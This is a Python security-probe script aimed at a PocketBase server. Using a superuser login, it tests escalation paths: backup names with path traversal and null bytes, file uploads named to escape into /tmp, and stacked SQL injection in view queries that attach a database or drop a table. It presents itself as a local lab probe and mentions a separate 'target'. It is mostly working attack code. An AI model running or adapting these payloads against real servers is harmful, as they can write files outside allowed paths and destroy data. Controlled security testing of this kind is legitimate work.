#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PB superuser -> file write / command execution escalation lab probe.

Run on the VPS against an isolated local PocketBase instance, e.g.:
  python3 pb_superuser_escalation_lab.py http://127.0.0.1:8090 lab@pb.local LabPass12345

Tests only; nothing here touches the target.
"""
import json
import os
import sys
import uuid
import urllib.request
import urllib.error

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8090"
IDENT = sys.argv[2] if len(sys.argv) > 2 else "lab@pb.local"
PW = sys.argv[3] if len(sys.argv) > 3 else "LabPass12345"

def req(method, path, body=None, token=None, ctype="application/json", timeout=15):
    url = BASE + path
    data = None
    headers = {}
    if body is not None:
        if isinstance(body, (bytes, bytearray)):
            data = bytes(body)
        else:
            data = json.dumps(body).encode()
        headers["Content-Type"] = ctype
    if token:
        headers["Authorization"] = token
    r = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, "ERR:%r" % (e,)

def line(label, status, text, limit=240):
    t = (text or "").replace("\n", " ")
    print("[%s] status=%s body=%s" % (label, status, t[:limit]))
    return status, text

print("=== PB superuser escalation lab probe ===")
print("base=%s ident=%s" % (BASE, IDENT))

st, body = req("GET", "/api/health")
line("health", st, body)

# --- login
st, body = req("POST", "/api/collections/_superusers/auth-with-password",
               {"identity": IDENT, "password": PW})
line("login", st, body)
tok = ""
try:
    tok = json.loads(body).get("token", "")
except Exception:
    pass
if not tok:
    print("FATAL: no superuser token; abort")
    sys.exit(2)
print("token_len=%d" % len(tok))

# --- A. auth-refresh
st, body = req("POST", "/api/collections/_superusers/auth-refresh", token=tok)
line("A.auth-refresh", st, body)

# --- B. settings read/write (no exec surface expected; confirm what is writable)
st, body = req("GET", "/api/settings", token=tok)
line("B.settings.get", st, body, 160)
try:
    s = json.loads(body)
    print("   settings.meta=%s" % json.dumps(s.get("meta", {}))[:200])
    print("   settings.backups=%s" % json.dumps(s.get("backups", {}))[:200])
except Exception:
    s = {}

st, body = req("PATCH", "/api/settings", {"meta": {"appName": "p33probe"}}, token=tok)
line("B.settings.patch.meta", st, body, 120)
# revert
req("PATCH", "/api/settings", {"meta": {"appName": (s.get("meta") or {}).get("appName", "PocketBase")}}, token=tok)

# --- C. backups: create/list/download/restore + name validation
st, body = req("POST", "/api/backups", {"name": "p33lab_backup"}, token=tok)
line("C.backup.create", st, body)
st, body = req("GET", "/api/backups", token=tok)
line("C.backup.list", st, body, 400)
st, body = req("GET", "/api/backups/p33lab_backup.zip", token=tok)
line("C.backup.download", st, ("len=%d magic=%r" % (len(body), body[:4])))

for bad in ["../p33trav", "../../tmp/p33trav", "a/b", "p33lab_backup.zip", "", "x" * 300, "p33\x00x"]:
    st, body = req("POST", "/api/backups", {"name": bad}, token=tok)
    line("C.backup.badname(%r)" % bad[:40], st, body, 160)

# --- D. file-field upload filename traversal
# create collection with a file field
coll = {
    "name": "p33_files",
    "type": "base",
    "listRule": None, "viewRule": None, "createRule": None, "updateRule": None, "deleteRule": None,
    "schema": [
        {"name": "f", "type": "file", "maxSelect": 1, "maxSize": 2097152, "mimeTypes": []},
    ],
    "fields": [
        {"name": "f", "type": "file", "maxSelect": 1, "maxSize": 2097152, "mimeTypes": []},
    ],
}
st, body = req("POST", "/api/collections", coll, token=tok)
line("D.collection.create", st, body, 200)
cid = ""
try:
    cid = json.loads(body).get("id", "")
except Exception:
    pass

def multipart_upload(path, field, filename, content, token):
    boundary = "----p33" + uuid.uuid4().hex
    parts = []
    parts.append(("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\nContent-Type: text/plain\r\n\r\n" % (boundary, field, filename)).encode())
    parts.append(content.encode() if isinstance(content, str) else content)
    parts.append(("\r\n--%s--\r\n" % boundary).encode())
    data = b"".join(parts)
    return req("POST", path, data, token=token, ctype="multipart/form-data; boundary=" + boundary)

if cid:
    marker = "P33_ESCAPE_%s" % uuid.uuid4().hex[:8]
    for fn in ["../../../../tmp/p33_escape.txt", "..\\..\\..\\..\\tmp\\p33_escape2.txt", "p33_plain.txt"]:
        st, body = multipart_upload("/api/collections/p33_files/records", "f", fn, marker, tok)
        line("D.upload(%r)" % fn, st, body, 260)
        if st == 200:
            try:
                rec = json.loads(body)
                print("   stored_f=%r id=%s" % (rec.get("f"), rec.get("id")))
            except Exception:
                pass

# --- E. view collection SQL injection
for q in [
    "SELECT 1 AS x",
    "SELECT 1 AS x; ATTACH DATABASE '/tmp/p33_attach.db' AS p33",
    "SELECT name FROM sqlite_master",
    "SELECT 1 AS x; DROP TABLE p33_files",
]:
    st, body = req("POST", "/api/collections", {
        "name": "p33_view_%s" % uuid.uuid4().hex[:6],
        "type": "view",
        "viewQuery": q,
        "schema": [], "fields": [],
    }, token=tok)
    line("E.view(%r)" % q[:50], st, body, 200)

# --- F. cleanup test collections
st, body = req("GET", "/api/collections?perPage=100", token=tok)
try:
    for c in json.loads(body).get("items", []):
        if c.get("name", "").startswith("p33_"):
            st2, b2 = req("DELETE", "/api/collections/" + c["id"], token=tok)
            line("F.cleanup(%s)" % c["name"], st2, b2, 80)
except Exception as e:
    print("cleanup err", e)

print("=== done ===")
